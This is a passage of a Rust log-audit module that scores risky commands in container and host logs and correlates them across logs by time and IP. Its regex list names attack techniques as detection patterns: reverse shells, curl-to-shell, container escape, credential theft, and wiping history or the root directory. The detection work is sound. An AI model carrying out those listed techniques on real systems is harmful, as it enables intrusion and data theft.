//! Cross-source audit-log correlation (``checkBox_65`` / ``audit.correlate``).
//!
//! Port of ``fnet/features/audit.py``: score risky container/host commands,
//! cluster them by time, correlate with successful records of other logs
//! listed in ``log_extra_paths`` and emit exec-side ↔ matched-side IP pairs.

use std::borrow::Cow;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::net::IpAddr;
use std::path::{Component, Path, PathBuf};
use std::sync::{Arc, OnceLock};

use fnet_core::context::FeatureContext;
use fnet_core::logfile::{self, LogFile, LogRecord, MAX_RECORDS};
use regex::{Regex, RegexBuilder, RegexSet, RegexSetBuilder};
use serde_json::Value;

use crate::common::{clean_cell, table};
use crate::logs::{self, csv_line, py_float_repr, py_str_repr, py_truthy_str, py_value_str};

const MAX_EXTRA_PATHS: usize = 8;
const PARALLEL_SCAN_MIN_RECORDS: usize = 4_000;
const MAX_RISKY: usize = 40;
const MAX_CLUSTERS: usize = 20;
const MAX_CANDIDATES: usize = 6;
const MAX_FINDINGS: usize = 60;
const MAX_PAIR_FINDINGS: usize = 10;
const MAX_PAIR_ROWS: usize = 20;
const MAX_CORRELATION_FINDINGS: usize = 20;
const CANCEL_EVERY: usize = 512;
const STRONG_WEIGHT: i64 = 50;
const DEFAULT_THRESHOLD: i64 = 45;

const RISK_PATTERNS: &[(&str, &str, i64)] = &[
    (r"\|\s*(?:sudo\s+)?(?:ba|z|k)?sh\b", "管道直接执行 shell", 60),
    (
        r"\|\s*(?:python[0-9.]*|perl|ruby|php|node)\b",
        "管道执行解释器",
        55,
    ),
    (r"\bbase64\s+(?:-d|--decode|-D)\b", "base64 解码后执行", 45),
    (r"\beval\b", "eval 执行", 40),
    (r"\b(?:curl|wget)\b[^|;\n]*\|\s*\S", "下载后直接管道执行", 50),
    (
        r"\b(?:curl|wget)\b[^|;\n]*(?:-o|--output|-O)\s*\S*/tmp/",
        "下载落地到 /tmp",
        35,
    ),
    (r"/dev/(?:tcp|udp)/", "bash 反弹 shell", 70),
    (r"\bnc\b[^|;\n]*\s-[a-z]*e\s", "netcat 反弹 shell", 70),
    (r"\b(?:ba|z|k)?sh\s+-i\b", "交互式 shell", 40),
    (r"\bsocat\b", "socat 隧道", 40),
    (r"\b(?:insmod|modprobe)\b", "加载内核模块", 45),
    (r"\bnsenter\b", "nsenter 逃逸", 70),
    (
        r"/var/run/docker\.sock|/run/(?:docker\.sock|containerd/containerd\.sock)",
        "访问容器运行时 socket",
        65,
    ),
    (
        r"/var/lib/kubelet|/etc/kubernetes/(?:admin|controller-manager)\.conf|/var/run/secrets/kubernetes\.io",
        "访问集群凭据 / kubelet",
        65,
    ),
    (
        r"\b(?:crontab|systemctl\s+enable)\b|/etc/cron",
        "写入持久化任务",
        35,
    ),
    (r"(?:^|[;&|]\s*)(?:useradd|adduser|passwd)\b", "账号变更", 30),
    (
        r"\b(?:history\s+-c|\.bash_history|unset\s+HISTFILE)",
        "清理命令历史",
        40,
    ),
    (
        r"\brm\s+-(?:[A-Za-z]*r[A-Za-z]*f|[A-Za-z]*f[A-Za-z]*r)\s+/(?:\s|$)",
        "删除根目录",
        60,
    ),
    (r"\bshred\b", "破坏性删除", 30),
    (r"\b(?:nmap|masscan|zmap)\b", "内网扫描", 30),
    (r"\b(?:mimikatz|procdump|lsass)\b", "凭据窃取", 60),
    (
        r"\b(?:curl|wget)\b\s+https?://(?:\d{1,3}\.){3}\d{1,3}",
        "直连 IP 下载",
        30,
    ),
    (
        r"\bchmod\s+(?:[0-7]*[1357](?:\s|$)|\+x\b)",
        "赋予可执行权限",
        25,
    ),
    (
        r"\b(?:python[0-9.]*|perl|ruby)\s+-[ce]\b[^|;\n]*(?:socket|pty|subprocess|os\.system|base64)",
        "解释器内联执行可疑代码",
        60,
    ),
];

const COMMAND_FIELDS: &[&str] = &[
    "command",
    "cmd",
    "command_line",
    "cmdline",
    "argv",
    "exec_command",
    "process",
    "process_command",
    "script",
];

const STATE_FIELDS: &[&str] = &[
    "success",
    "succeeded",
    "ok",
    "result",
    "outcome",
    "auth_result",
    "status",
    "code",
    "response_code",
    "http_status",
];

const EXTRA_TIME_FIELDS: &[&str] = &[
    "requestReceivedTimestamp",
    "stageTimestamp",
    "eventTime",
    "creationTimestamp",
];

const ENTITY_FIELDS: &[&str] = &[
    "docker_ip",
    "container_ip",
    "pod_ip",
    "node_ip",
    "host_ip",
    "client_ip",
    "remote_ip",
    "src_ip",
    "source_ip",
    "source_ips",
    "ip_address",
    "address",
    "ip",
];

const TRUE_WORDS: &[&str] = &[
    "true",
    "1",
    "yes",
    "y",
    "ok",
    "success",
    "succeeded",
    "allowed",
    "accepted",
    "pass",
    "passed",
];
const FALSE_WORDS: &[&str] = &[
    "false",
    "0",
    "no",
    "n",
    "fail",
    "failed",
    "failure",
    "denied",
    "rejected",
    "unauthorized",
    "forbidden",
];

const CORRELATION_HEADERS: &[&str] = &[
    "时间",
    "执行侧位置",
    "命令",
    "风险分",
    "关联侧位置",
    "关联记录",
    "关联实体 IP",
    "该 IP 出现次数",
];
const TIMELINE_HEADERS: &[&str] = &[
    "风险分",
    "时间",
    "来源日志",
    "行号",
    "实体字段",
    "实体 IP",
    "命令",
    "命中特征",
];

// ---------------------------------------------------------------------------
// Regexes
// ---------------------------------------------------------------------------

fn risk_set() -> &'static RegexSet {
    static SET: OnceLock<RegexSet> = OnceLock::new();
    SET.get_or_init(|| {
        let patterns: Vec<&str> = RISK_PATTERNS.iter().map(|(pattern, _, _)| *pattern).collect();
        RegexSetBuilder::new(patterns)
            .case_insensitive(true)
            .build()
            .unwrap()
    })
}

fn readonly_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        RegexBuilder::new(
            r"^\s*(?:sudo\s+)?(?:ls|cat|ps|df|free|uptime|whoami|id|pwd|hostname|uname|env|mount|netstat|ss|ifconfig|ip|top|grep|egrep|find|tail|head|wc|stat|date|echo|printf|sort|uniq|awk|sed|du|file|which|type|lsblk|lsof)\b",
        )
        .case_insensitive(true)
        .build()
        .unwrap()
    })
}

fn field_edge_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r",\s*[A-Za-z][A-Za-z0-9 _./-]{0,30}\s*:").unwrap())
}

fn trunc_tail_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^\s*(?:\||;|&&)").unwrap())
}

fn fail_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        RegexBuilder::new(
            r"unauthori[sz]ed|forbidden|denied|invalid|failed|failure|refused|rejected|error|exception|panic|fatal|timeout|timed out",
        )
        .case_insensitive(true)
        .build()
        .unwrap()
    })
}

fn command_label_res() -> &'static Vec<Regex> {
    static RES: OnceLock<Vec<Regex>> = OnceLock::new();
    RES.get_or_init(|| {
        COMMAND_FIELDS
            .iter()
            .map(|name| {
                RegexBuilder::new(&format!(
                    r"(?:^|[,;:]\s*){}\s*[:=]\s*",
                    regex::escape(name)
                ))
                .case_insensitive(true)
                .build()
                .unwrap()
            })
            .collect()
    })
}

// ---------------------------------------------------------------------------
// Command risk scoring
// ---------------------------------------------------------------------------

pub fn command_risk(command: &str, threshold: i64) -> (i64, Vec<String>) {
    if command.trim().is_empty() {
        return (0, Vec::new());
    }
    let matched = risk_set().matches(command);
    let mut labels: Vec<String> = Vec::new();
    let mut score = 0i64;
    let mut strong = false;
    for (index, (_, label, weight)) in RISK_PATTERNS.iter().enumerate() {
        if matched.matched(index) {
            labels.push((*label).to_string());
            score += *weight;
            if *weight >= STRONG_WEIGHT {
                strong = true;
            }
        }
    }
    if labels.is_empty() {
        return (0, Vec::new());
    }
    if !strong && readonly_re().is_match(command) {
        score = score.min((threshold - 1).max(0));
    }
    (score.min(100), labels)
}

fn command_extent(text: &str, bare_comma: bool) -> String {
    let mut cut = field_edge_re()
        .find(text)
        .map(|matched| matched.start())
        .unwrap_or(text.len());
    if bare_comma {
        if let Some(comma) = text.find(", ") {
            if comma < cut && quotes_balanced(&text[..comma]) {
                cut = comma;
            }
        }
    }
    let slice = &text[..cut];
    slice
        .trim()
        .trim_end_matches([',', ';'])
        .trim()
        .to_string()
}

fn quotes_balanced(text: &str) -> bool {
    ['\'', '"']
        .iter()
        .all(|quote| text.chars().filter(|ch| ch == quote).count() % 2 == 0)
}

#[inline]
fn command_keyword_at(bytes: &[u8], index: usize) -> bool {
    match bytes[index] | 0x20 {
        b'c' => {
            let remaining = bytes.len() - index;
            (remaining >= 7
                && (bytes[index + 1] | 0x20) == b'o'
                && bytes[index..index + 7].eq_ignore_ascii_case(b"command"))
                || (remaining >= 3
                    && (bytes[index + 1] | 0x20) == b'm'
                    && bytes[index..index + 3].eq_ignore_ascii_case(b"cmd"))
        }
        b'a' => {
            bytes.len() - index >= 4
                && (bytes[index + 1] | 0x20) == b'r'
                && bytes[index..index + 4].eq_ignore_ascii_case(b"argv")
        }
        b'p' => {
            bytes.len() - index >= 7
                && (bytes[index + 1] | 0x20) == b'r'
                && bytes[index..index + 7].eq_ignore_ascii_case(b"process")
        }
        b's' => {
            bytes.len() - index >= 6
                && (bytes[index + 1] | 0x20) == b'c'
                && bytes[index..index + 6].eq_ignore_ascii_case(b"script")
        }
        _ => false,
    }
}

/// Cheap necessary condition for a command label regex match: an ASCII line
/// must contain ``:``/``=`` and one of the minimal command field names.
fn raw_may_contain_command_label(raw: &str) -> bool {
    let bytes = raw.as_bytes();
    let mut has_separator = false;
    let mut has_keyword = false;
    for (index, &byte) in bytes.iter().enumerate() {
        if byte >= 0x80 {
            return true;
        }
        if byte == b':' || byte == b'=' {
            has_separator = true;
        }
        if !has_keyword && command_keyword_at(bytes, index) {
            has_keyword = true;
        }
        if has_separator && has_keyword {
            return true;
        }
    }
    false
}

fn command_label_offset(raw: &str) -> isize {
    if !raw_may_contain_command_label(raw) {
        return -1;
    }
    for regex in command_label_res() {
        if let Some(matched) = regex.find(raw) {
            return matched.end() as isize;
        }
    }
    -1
}

fn trunc_tail_matches(tail: &str) -> bool {
    if !tail.is_ascii() {
        return trunc_tail_re().is_match(tail);
    }
    let bytes = tail.as_bytes();
    let mut index = 0usize;
    while index < bytes.len()
        && matches!(bytes[index], b' ' | b'\t' | b'\n' | b'\r' | 0x0b | 0x0c)
    {
        index += 1;
    }
    let Some(&first) = bytes.get(index) else {
        return false;
    };
    first == b'|'
        || first == b';'
        || (first == b'&' && bytes.get(index + 1) == Some(&b'&'))
}

fn looks_truncated(value: &str, raw: &str) -> bool {
    if raw.trim_start().starts_with('{') {
        return false;
    }
    if value.is_empty() {
        return command_label_offset(raw) >= 0;
    }
    let Some(position) = raw.find(value) else {
        return false;
    };
    let tail = &raw[position + value.len()..];
    trunc_tail_matches(tail)
}

fn command_field_index(key: &str) -> Option<usize> {
    match key {
        "command" => Some(0),
        "cmd" => Some(1),
        "command_line" => Some(2),
        "cmdline" => Some(3),
        "argv" => Some(4),
        "exec_command" => Some(5),
        "process" => Some(6),
        "process_command" => Some(7),
        "script" => Some(8),
        _ => None,
    }
}

fn field_tail_digits(name: &str) -> Option<&str> {
    let bytes = name.as_bytes();
    if !bytes.last().map_or(false, |byte| byte.is_ascii_digit()) {
        return None;
    }
    let underscore = name.rfind('_')?;
    let digits = &name[underscore + 1..];
    if digits.is_empty() || !digits.bytes().all(|byte| byte.is_ascii_digit()) {
        return None;
    }
    Some(digits)
}

fn simple_indexed_tail<'a>(name: &'a str, key: &str) -> Option<&'a str> {
    if key.is_empty() {
        return None;
    }
    let digits = field_tail_digits(name)?;
    let prefix = &name[..name.len() - digits.len() - 1];
    if prefix == key
        || (prefix.len() > key.len()
            && prefix.ends_with(key)
            && prefix.as_bytes()[prefix.len() - key.len() - 1] == b'_')
    {
        Some(digits)
    } else {
        None
    }
}

fn fields_simple_normalized(record: &LogRecord) -> bool {
    record
        .fields
        .iter()
        .all(|(field_name, _)| logfile::is_normalized_key(field_name))
}

fn simple_field_value_ref<'a>(record: &'a LogRecord, key: &str) -> Option<Cow<'a, str>> {
    if key.is_empty() {
        return None;
    }
    let mut indexed: Vec<(i64, &'a str)> = Vec::new();
    for (field_name, raw_value) in record.fields.iter() {
        let text = raw_value.trim();
        if text.is_empty() {
            continue;
        }
        if field_name == key {
            return Some(Cow::Borrowed(text));
        }
        if let Some(tail) = simple_indexed_tail(field_name, key) {
            if let Ok(index) = tail.parse::<i64>() {
                indexed.push((index, text));
            }
        }
    }
    if indexed.is_empty() {
        return None;
    }
    indexed.sort_by_key(|(index, _)| *index);
    let mut joined = String::new();
    for (_, value) in indexed {
        if !joined.is_empty() {
            joined.push(' ');
        }
        joined.push_str(value);
    }
    Some(Cow::Owned(joined))
}

/// Fast path for records whose field names are already normalized: looks up
/// all command fields in one pass instead of rescanning the field map per
/// candidate name.
fn command_of_simple(record: &LogRecord) -> Option<String> {
    const CANDIDATES: usize = COMMAND_FIELDS.len();
    let mut exact: [Option<&str>; CANDIDATES] = [None; CANDIDATES];
    let mut indexed: Vec<(usize, i64, &str)> = Vec::new();
    for (field_name, raw_value) in record.fields.iter() {
        if !logfile::is_normalized_key(field_name) {
            return None;
        }
        let text = raw_value.trim();
        if text.is_empty() {
            continue;
        }
        if let Some(candidate) = command_field_index(field_name) {
            if exact[candidate].is_none() {
                exact[candidate] = Some(text);
            }
        }
        if let Some(digits) = field_tail_digits(field_name) {
            if let Ok(index) = digits.parse::<i64>() {
                let prefix = &field_name[..field_name.len() - digits.len() - 1];
                for (candidate, key) in COMMAND_FIELDS.iter().enumerate() {
                    if prefix == *key
                        || (prefix.len() > key.len()
                            && prefix.ends_with(key)
                            && prefix.as_bytes()[prefix.len() - key.len() - 1] == b'_')
                    {
                        indexed.push((candidate, index, text));
                        break;
                    }
                }
            }
        }
    }
    if !indexed.is_empty() {
        indexed.sort_by_key(|(candidate, index, _)| (*candidate, *index));
    }
    for candidate in 0..CANDIDATES {
        if let Some(value) = exact[candidate] {
            return Some(value.to_string());
        }
        if let Some(start) = indexed.iter().position(|(slot, _, _)| *slot == candidate) {
            let mut joined = String::new();
            for &(slot, _, value) in &indexed[start..] {
                if slot != candidate {
                    break;
                }
                if !joined.is_empty() {
                    joined.push(' ');
                }
                joined.push_str(value);
            }
            return Some(joined);
        }
    }
    Some(String::new())
}

fn command_of_fields_slow(record: &LogRecord) -> String {
    let mut value = String::new();
    for name in COMMAND_FIELDS {
        value = field_value(record, name);
        if !value.is_empty() {
            break;
        }
    }
    value
}

pub fn command_of(record: &LogRecord) -> String {
    let raw = &record.raw;
    if record.fields.is_empty() {
        if raw.trim_start().starts_with('{') {
            return String::new();
        }
        let position = command_label_offset(raw);
        if position < 0 {
            return String::new();
        }
        return command_extent(&raw[position as usize..], true);
    }
    let value = match command_of_simple(record) {
        Some(value) => value,
        None => command_of_fields_slow(record),
    };
    if value.is_empty() {
        if raw.trim_start().starts_with('{') {
            return String::new();
        }
        let position = command_label_offset(raw);
        if position < 0 {
            return String::new();
        }
        return command_extent(&raw[position as usize..], true);
    }
    if !looks_truncated(&value, raw) {
        return value;
    }
    let mut position: isize = raw.find(&value).map(|pos| pos as isize).unwrap_or(-1);
    if position < 0 {
        position = command_label_offset(raw);
    }
    if position < 0 {
        return value;
    }
    let text = command_extent(&raw[position as usize..], false);
    if text.starts_with(value.trim()) {
        text
    } else {
        value
    }
}

// ---------------------------------------------------------------------------
// Field access
// ---------------------------------------------------------------------------

fn key_matches(field_name: &str, key: &str) -> bool {
    if logfile::is_normalized_key(field_name) {
        field_name == key
    } else {
        logfile::norm_key(field_name) == key
    }
}

fn indexed_tail<'a>(normalized: &'a str, key: &str) -> Option<&'a str> {
    if key.is_empty() {
        return None;
    }
    let bytes = normalized.as_bytes();
    let key_bytes = key.as_bytes();
    if bytes.len() >= key_bytes.len() + 2 {
        let mut i = bytes.len() - key_bytes.len() - 1;
        loop {
            if i >= 1
                && &bytes[i..i + key_bytes.len()] == key_bytes
                && bytes[i - 1] == b'_'
                && bytes[i + key_bytes.len()] == b'_'
            {
                return Some(&normalized[i + key_bytes.len() + 1..]);
            }
            if i == 1 {
                break;
            }
            i -= 1;
        }
    }
    if bytes.len() > key_bytes.len()
        && bytes.starts_with(key_bytes)
        && bytes[key_bytes.len()] == b'_'
    {
        return Some(&normalized[key_bytes.len() + 1..]);
    }
    None
}

fn indexed_values(record: &LogRecord, name: &str) -> Vec<String> {
    if record.fields.is_empty() {
        return Vec::new();
    }
    let key_owned;
    let key: &str = if logfile::is_normalized_key(name) {
        name
    } else {
        key_owned = logfile::norm_key(name);
        &key_owned
    };
    let mut found: Vec<(i64, String)> = Vec::new();
    for (field_name, raw_value) in record.fields.iter() {
        let text = raw_value.trim();
        if text.is_empty() {
            continue;
        }
        let normalized_owned;
        let normalized: &str = if logfile::is_normalized_key(field_name) {
            field_name
        } else {
            normalized_owned = logfile::norm_key(field_name);
            &normalized_owned
        };
        let Some(tail) = indexed_tail(normalized, key) else {
            continue;
        };
        if !tail.is_empty() && tail.bytes().all(|byte| byte.is_ascii_digit()) {
            if let Ok(index) = tail.parse::<i64>() {
                found.push((index, text.to_string()));
            }
        }
    }
    found.sort_by_key(|pair| pair.0);
    found.into_iter().map(|(_, text)| text).collect()
}

fn field_match(record: &LogRecord, name: &str) -> (String, String) {
    if record.fields.is_empty() {
        return (String::new(), String::new());
    }
    let key_owned;
    let key: &str = if logfile::is_normalized_key(name) {
        name
    } else {
        key_owned = logfile::norm_key(name);
        &key_owned
    };
    let mut exact: Option<&str> = None;
    let mut alternative: Option<(&str, &str)> = None;
    for (field_name, raw_value) in record.fields.iter() {
        let text = raw_value.trim();
        if text.is_empty() {
            continue;
        }
        if exact.is_none() && field_name == key {
            exact = Some(text);
        }
        if alternative.is_none() {
            let matches_key = if logfile::is_normalized_key(field_name) {
                field_name == key
            } else {
                logfile::norm_key(field_name) == key
            };
            if matches_key {
                alternative = Some((field_name, text));
            } else if field_name.contains('.') {
                let last = field_name.rsplit('.').next().unwrap_or("");
                if key_matches(last, key) {
                    alternative = Some((field_name, text));
                }
            }
        }
    }
    if let Some(value) = exact {
        return (name.to_string(), value.to_string());
    }
    if let Some((field, value)) = alternative {
        return (field.to_string(), value.to_string());
    }
    let joined = indexed_values(record, name).join(" ");
    if !joined.is_empty() {
        return (name.to_string(), joined);
    }
    (String::new(), String::new())
}

fn field_value(record: &LogRecord, name: &str) -> String {
    field_match(record, name).1
}

fn is_ip(value: &str) -> bool {
    value.trim().parse::<IpAddr>().is_ok()
}

fn extra_field_value<'a>(record: &'a LogRecord, name: &str) -> Option<Cow<'a, str>> {
    if fields_simple_normalized(record) {
        let key = logfile::norm_key(name);
        return simple_field_value_ref(record, &key);
    }
    let (_, value) = field_match(record, name);
    if value.is_empty() {
        None
    } else {
        Some(Cow::Owned(value))
    }
}

fn record_epoch(record: &LogRecord) -> Option<f64> {
    if let Some(epoch) = record.epoch {
        return Some(epoch);
    }
    for name in EXTRA_TIME_FIELDS {
        let Some(value) = extra_field_value(record, name) else {
            continue;
        };
        if value.is_empty() {
            continue;
        }
        let (_, epoch) = logfile::parse_time(value.as_ref());
        if epoch.is_some() {
            return epoch;
        }
    }
    None
}

fn dt_from_epoch(epoch: f64) -> String {
    if let Some(stamp) = chrono::DateTime::from_timestamp(epoch.floor() as i64, 0) {
        stamp.format("%Y-%m-%d %H:%M:%S").to_string()
    } else {
        String::new()
    }
}

fn record_time(record: &LogRecord) -> String {
    if !record.time.is_empty() {
        return record.time.clone();
    }
    for name in EXTRA_TIME_FIELDS {
        let Some(value) = extra_field_value(record, name) else {
            continue;
        };
        if value.is_empty() {
            continue;
        }
        let (_, epoch) = logfile::parse_time(value.as_ref());
        if let Some(epoch) = epoch {
            return dt_from_epoch(epoch);
        }
    }
    String::new()
}

pub fn success_state(record: &LogRecord) -> Option<bool> {
    let simple = fields_simple_normalized(record);
    for name in STATE_FIELDS {
        let value: Cow<str> = if simple {
            match simple_field_value_ref(record, name) {
                Some(value) => value,
                None => continue,
            }
        } else {
            let (_, value) = field_match(record, name);
            if value.is_empty() {
                continue;
            }
            Cow::Owned(value)
        };
        let text = value.trim();
        if text.is_empty() {
            continue;
        }
        let low_storage;
        let low: &str = if text.is_ascii() {
            text
        } else {
            low_storage = text.to_lowercase();
            &low_storage
        };
        if matches!(*name, "status" | "code" | "response_code" | "http_status") {
            let bytes = low.as_bytes();
            if bytes.len() == 3 && bytes.iter().all(|byte| byte.is_ascii_digit()) {
                let code = low.parse::<i64>().unwrap_or(0);
                return Some((200..400).contains(&code) || code == 101);
            }
            if !bytes.is_empty() && bytes.iter().all(|byte| byte.is_ascii_digit()) {
                continue;
            }
        }
        let ascii = text.is_ascii();
        let matches_word = |word: &str| -> bool {
            if ascii {
                low.eq_ignore_ascii_case(word)
            } else {
                low == word
            }
        };
        if TRUE_WORDS.iter().any(|word| matches_word(word)) {
            return Some(true);
        }
        if FALSE_WORDS.iter().any(|word| matches_word(word)) {
            return Some(false);
        }
    }
    if record.level == "good" {
        return Some(true);
    }
    if record.level == "warn" || record.level == "error" {
        return Some(false);
    }
    let text = if record.message.is_empty() {
        &record.raw
    } else {
        &record.message
    };
    if fail_re().is_match(text) {
        return Some(false);
    }
    None
}

fn entity_ip_cow<'a>(record: &'a LogRecord, exclude: &[String]) -> (Cow<'a, str>, Cow<'a, str>) {
    if fields_simple_normalized(record) {
        for name in ENTITY_FIELDS {
            if let Some(value) = simple_field_value_ref(record, name) {
                if !value.is_empty()
                    && is_ip(value.as_ref())
                    && !exclude.iter().any(|item| item.as_str() == value.as_ref())
                {
                    return (Cow::Borrowed(name), value);
                }
            }
        }
    } else {
        for name in ENTITY_FIELDS {
            let (field, value) = field_match(record, name);
            if !value.is_empty()
                && is_ip(&value)
                && !exclude.iter().any(|item| item == &value)
            {
                return (Cow::Owned(field), Cow::Owned(value));
            }
        }
    }
    for value in &record.ips {
        if is_ip(value) && !exclude.iter().any(|item| item == value) {
            return (Cow::Borrowed(""), Cow::Borrowed(value.as_str()));
        }
    }
    (Cow::Borrowed(""), Cow::Borrowed(""))
}

pub fn entity_ip(record: &LogRecord, exclude: &[String]) -> (String, String) {
    let (field, value) = entity_ip_cow(record, exclude);
    (field.into_owned(), value.into_owned())
}

fn ip_list(text: &str) -> Vec<String> {
    logfile::extract_ips(text)
        .into_iter()
        .filter(|ip| is_ip(ip))
        .collect()
}

// ---------------------------------------------------------------------------
// Parameters and input
// ---------------------------------------------------------------------------

fn param_text(value: Option<&Value>) -> String {
    match value {
        None => "None".to_string(),
        Some(value) => py_value_str(value).trim().to_string(),
    }
}

fn int_param(value: Option<&Value>, default: i64) -> i64 {
    param_text(value).parse::<i64>().unwrap_or(default)
}

fn float_param(value: Option<&Value>, default: f64) -> f64 {
    match param_text(value).parse::<f64>() {
        Ok(number) if number.is_finite() => number,
        _ => default,
    }
}

fn format_g(value: f64) -> String {
    if value == 0.0 {
        return "0".to_string();
    }
    if value.fract() == 0.0 && value.abs() < 1e16 {
        return format!("{}", value as i64);
    }
    format!("{}", value)
}

pub(crate) fn py_path_str(path: &Path) -> String {
    let mut parts: Vec<String> = Vec::new();
    let mut absolute = false;
    let mut prefix = String::new();
    for component in path.components() {
        match component {
            Component::Prefix(item) => {
                prefix = item.as_os_str().to_string_lossy().to_string();
            }
            Component::RootDir => absolute = true,
            Component::CurDir => {}
            Component::ParentDir => parts.push("..".to_string()),
            Component::Normal(item) => parts.push(item.to_string_lossy().to_string()),
        }
    }
    let sep = std::path::MAIN_SEPARATOR.to_string();
    let joined = parts.join(&sep);
    let body = if absolute {
        format!("{sep}{joined}")
    } else if joined.is_empty() {
        ".".to_string()
    } else {
        joined
    };
    format!("{prefix}{body}")
}

fn resolve_path(path: &Path) -> String {
    match std::fs::canonicalize(path) {
        Ok(resolved) => {
            let text = resolved.to_string_lossy().to_string();
            #[cfg(windows)]
            {
                if let Some(rest) = text.strip_prefix(r"\\?\") {
                    return rest.to_string();
                }
            }
            text
        }
        Err(_) => py_path_str(path),
    }
}

fn extra_paths(ctx: &FeatureContext) -> Vec<String> {
    let raw = py_truthy_str(ctx.param("log_extra_paths"));
    let raw = raw.trim();
    if raw.is_empty() {
        return Vec::new();
    }
    let mut found: Vec<String> = Vec::new();
    let mut skipped = 0usize;
    for piece in raw.split(|ch| ch == ',' || ch == ';' || ch == '\n') {
        let text = piece.trim().trim_matches(|ch| ch == '"' || ch == '\'');
        if text.is_empty() {
            continue;
        }
        let expanded = fnet_core::paths::expanduser(text);
        let path = PathBuf::from(&expanded);
        let display = py_path_str(&path);
        if !path.exists() {
            ctx.report(
                &format!("log_extra_paths 中的文件不存在，已跳过: {display}"),
                "warn",
            );
            continue;
        }
        if path.is_dir() {
            ctx.report(
                &format!("log_extra_paths 指向目录，已跳过: {display}"),
                "warn",
            );
            continue;
        }
        if !logfile::is_log_input(&path) {
            ctx.report(
                &format!(
                    "log_extra_paths 中的文件不是可解析的文本日志，已跳过: {display}"
                ),
                "warn",
            );
            continue;
        }
        let resolved = resolve_path(&path);
        if found.iter().any(|item| item == &resolved) {
            continue;
        }
        if found.len() >= MAX_EXTRA_PATHS {
            skipped += 1;
            continue;
        }
        found.push(resolved);
    }
    if skipped > 0 {
        ctx.report(
            &format!(
                "log_extra_paths 最多关联 {MAX_EXTRA_PATHS} 个文件，其余 {skipped} 个已忽略"
            ),
            "warn",
        );
    }
    found
}

fn load_many(ctx: &FeatureContext) -> Vec<Arc<LogFile>> {
    let kind = if ctx.input_kind.is_empty() {
        "pcap"
    } else {
        ctx.input_kind.as_str()
    };
    let primary = ctx.pcap.clone();
    let mut paths: Vec<String> = Vec::new();
    if !primary.is_empty() && (kind == "log" || logfile::is_log_input(&primary)) {
        let expanded = fnet_core::paths::expanduser(&primary);
        paths.push(resolve_path(&expanded));
    }
    for path in extra_paths(ctx) {
        if !paths.iter().any(|item| item == &path) {
            paths.push(path);
        }
    }
    let mut logs: Vec<Arc<LogFile>> = Vec::new();
    for path in paths {
        let log = logfile::parse_path_shared(&path, MAX_RECORDS);
        if log.records.is_empty() {
            ctx.report(
                &format!("日志没有可解析的记录，已跳过: {path}"),
                "warn",
            );
            continue;
        }
        if log.truncated {
            ctx.report(
                &format!(
                    "日志超过解析上限（{MAX_RECORDS} 行），只分析了前 {} 条记录: {path}",
                    log.records.len()
                ),
                "warn",
            );
        }
        logs.push(log);
    }
    logs
}

fn log_name(log: &LogFile) -> String {
    Path::new(&log.path)
        .file_name()
        .map(|name| name.to_string_lossy().to_string())
        .filter(|name| !name.is_empty())
        .unwrap_or_else(|| log.path.clone())
}

fn csv_text(headers: &[&str], rows: &[Vec<String>]) -> String {
    let mut out = String::new();
    let header_cells: Vec<String> = headers.iter().map(|item| item.to_string()).collect();
    out.push_str(&csv_line(&header_cells));
    for row in rows {
        out.push_str(&csv_line(row));
    }
    out
}

// ---------------------------------------------------------------------------
// Correlation
// ---------------------------------------------------------------------------

struct Seed {
    log_index: usize,
    record_index: usize,
    command: String,
    score: i64,
    labels: Vec<String>,
    ip_field: String,
    ip: String,
    epoch: Option<f64>,
    time: String,
}

struct Candidate {
    log_index: usize,
    record_index: usize,
    ip_field: String,
    ip: String,
    ip_total: usize,
}

struct Cluster {
    start: f64,
    end: f64,
    seeds: Vec<usize>,
    score: i64,
}

struct FindingState {
    written: usize,
    dropped: usize,
}

struct FindingPayload {
    summary: String,
    detail: String,
    level: &'static str,
    extra: Vec<(String, String)>,
}

fn emit_finding(
    ctx: &mut FeatureContext,
    state: &mut FindingState,
    limit: usize,
    payload: &FindingPayload,
) {
    if state.written >= limit {
        state.dropped += 1;
        return;
    }
    let mut extra = BTreeMap::new();
    for (key, value) in &payload.extra {
        extra.insert(key.clone(), value.clone());
    }
    match ctx.add_finding(
        "log",
        &payload.summary,
        "",
        &payload.detail,
        payload.level,
        Some(extra),
    ) {
        Some(_) => state.written += 1,
        None => state.dropped += 1,
    }
}

fn window_candidates(
    logs: &[Arc<LogFile>],
    timed_index: &[Vec<(f64, usize)>],
    ip_counts: &[HashMap<String, usize>],
    skip_index: usize,
    low: f64,
    high: f64,
    ctx: &FeatureContext,
) -> Result<Vec<Candidate>, ()> {
    let mut candidates: Vec<Candidate> = Vec::new();
    for (index, log) in logs.iter().enumerate() {
        if index == skip_index {
            continue;
        }
        let stamps = &timed_index[index];
        if stamps.is_empty() {
            continue;
        }
        let start = stamps.partition_point(|(epoch, _)| *epoch < low);
        let end = stamps.partition_point(|(epoch, _)| *epoch <= high);
        for (_, record_index) in &stamps[start..end] {
            ctx.check_cancel().map_err(|_| ())?;
            let record = &log.records[*record_index];
            if success_state(record) != Some(true) {
                continue;
            }
            let (field, ip) = entity_ip_cow(record, &[]);
            let ip_total = if !ip.is_empty() {
                ip_counts[index].get(ip.as_ref()).copied().unwrap_or(0)
            } else {
                0
            };
            candidates.push(Candidate {
                log_index: index,
                record_index: *record_index,
                ip_field: field.into_owned(),
                ip: ip.into_owned(),
                ip_total,
            });
        }
    }
    Ok(candidates)
}

fn field_or_ip(field: &str) -> &str {
    if field.is_empty() {
        "ip"
    } else {
        field
    }
}

fn time_or_dash(time: &str) -> &str {
    if time.is_empty() {
        "-"
    } else {
        time
    }
}

fn time_or_wushijian(time: &str) -> &str {
    if time.is_empty() {
        "无时间戳"
    } else {
        time
    }
}

fn audit_worker_count() -> usize {
    std::thread::available_parallelism()
        .map(|count| count.get())
        .unwrap_or(1)
        .clamp(1, 16)
}

fn plan_scan_tasks(logs: &[Arc<LogFile>], threads: usize) -> Vec<(usize, usize, usize)> {
    let total = logs.iter().map(|log| log.records.len()).sum::<usize>();
    let mut tasks = Vec::new();
